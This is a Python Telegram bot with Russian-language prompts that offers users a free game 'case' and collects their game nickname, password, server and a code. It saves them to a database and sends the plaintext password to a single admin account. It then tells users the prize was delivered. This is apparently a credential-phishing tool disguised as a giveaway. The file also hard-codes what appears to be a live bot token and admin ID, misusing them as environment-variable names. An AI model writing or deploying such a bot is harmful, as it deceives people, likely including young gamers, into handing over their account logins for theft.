import os
import asyncio
import aiosqlite
from dotenv import load_dotenv
from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import Message, CallbackQuery
from aiogram.utils.keyboard import InlineKeyboardBuilder

load_dotenv()
BOT_TOKEN = os.getenv("9169435964:AAE3cBX1zSGzRIdkcan_BWa1vQVRJJATlgw")
ADMIN_ID = int(os.getenv("644171616"))
DB_PATH = "cases.db"

bot = Bot(BOT_TOKEN)
dp = Dispatcher()

class Form(StatesGroup):
    nick = State()
    password = State()
    server = State()
    code = State()

async def init_db():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("""
            CREATE TABLE IF NOT EXISTS requests (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                username TEXT,
                nick TEXT,
                password TEXT,
                server TEXT,
                code TEXT,
                status TEXT DEFAULT 'pending',
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        await db.commit()

async def save_request(user_id, username, nick, password, server, code):
    async with aiosqlite.connect(DB_PATH) as db:
        cur = await db.execute(
            "INSERT INTO requests (user_id, username, nick, password, server, code) VALUES (?,?,?,?,?,?)",
            (user_id, username, nick, password, server, code)
        )
        await db.commit()
        return cur.lastrowid

async def get_request(req_id):
    async with aiosqlite.connect(DB_PATH) as db:
        cur = await db.execute("SELECT user_id, nick FROM requests WHERE id=?", (req_id,))
        return await cur.fetchone()

async def set_status(req_id, status):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("UPDATE requests SET status=? WHERE id=?", (status, req_id))
        await db.commit()

def start_kb():
    kb = InlineKeyboardBuilder()
    kb.button(text="🎁 Получить кейс", callback_data="get_case")
    return kb.as_markup()

def admin_kb(req_id):
    kb = InlineKeyboardBuilder()
    kb.button(text="✅ Выдать", callback_data=f"approve:{req_id}")
    kb.button(text="❌ Отклонить", callback_data=f"reject:{req_id}")
    kb.adjust(2)
    return kb.as_markup()

@dp.message(Command("start"))
async def cmd_start(message: Message, state: FSMContext):
    await state.clear()
    await message.answer("Привет! Нажми кнопку, чтобы оставить заявку на кейс.", reply_markup=start_kb())

@dp.callback_query(F.data == "get_case")
async def cb_get_case(call: CallbackQuery, state: FSMContext):
    await state.set_state(Form.nick)
    await call.message.edit_text("1/4 Введи ник (nick_name):")
    await call.answer()

@dp.message(Form.nick)
async def step_nick(message: Message, state: FSMContext):
    await state.update_data(nick=message.text.strip())
    await state.set_state(Form.password)
    await message.answer("2/4 Введи пароль (password):")

@dp.message(Form.password)
async def step_password(message: Message, state: FSMContext):
    await state.update_data(password=message.text.strip())
    await state.set_state(Form.server)
    await message.answer("3/4 Введи сервер (server):")

@dp.message(Form.server)
async def step_server(message: Message, state: FSMContext):
    await state.update_data(server=message.text.strip())
    await state.set_state(Form.code)
    await message.answer("4/4 Введи код, если есть (или напиши «нет»):")

@dp.message(Form.code)
async def step_code(message: Message, state: FSMContext):
    code = message.text.strip()
    data = await state.get_data()
    await state.clear()

    req_id = await save_request(
        message.from_user.id,
        message.from_user.username or message.from_user.full_name,
        data["nick"], data["password"], data["server"], code
    )

    await message.answer(
        f"✅ Заявка #{req_id} отправлена.\nНик: {data['nick']}\nСервер: {data['server']}\nОжидай выдачи."
    )

    await bot.send_message(
        ADMIN_ID,
        f"🆕 Заявка #{req_id}\nОт: @{message.from_user.username or message.from_user.id}\n"
        f"Ник: {data['nick']}\nПароль: {data['password']}\nСервер: {data['server']}\nКод: {code}",
        reply_markup=admin_kb(req_id)
    )

@dp.callback_query(F.data.startswith("approve:"))
async def cb_approve(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID:
        await call.answer("Нет доступа", show_alert=True)
        return
    req_id = int(call.data.split(":")[1])
    row = await get_request(req_id)
    if not row:
        await call.answer("Заявка не найдена", show_alert=True)
        return
    await set_status(req_id, "approved")
    await call.message.edit_text(call.message.text + "\n\n✅ ВЫДАНО")
    await bot.send_message(row[0], f"🎉 Заявка #{req_id} одобрена — кейс выдан на аккаунт {row[1]}!")
    await call.answer("Готово")

@dp.callback_query(F.data.startswith("reject:"))
async def cb_reject(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID:
        await call.answer("Нет доступа", show_alert=True)
        return
    req_id = int(call.data.split(":")[1])
    row = await get_request(req_id)
    if not row:
        await call.answer("Заявка не найдена", show_alert=True)
        return
    await set_status(req_id, "rejected")
    await call.message.edit_text(call.message.text + "\n\n❌ ОТКЛОНЕНО")
    await bot.send_message(row[0], f"❌ Заявка #{req_id} отклонена.")
    await call.answer("Готово")

async def main():
    await init_db()
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
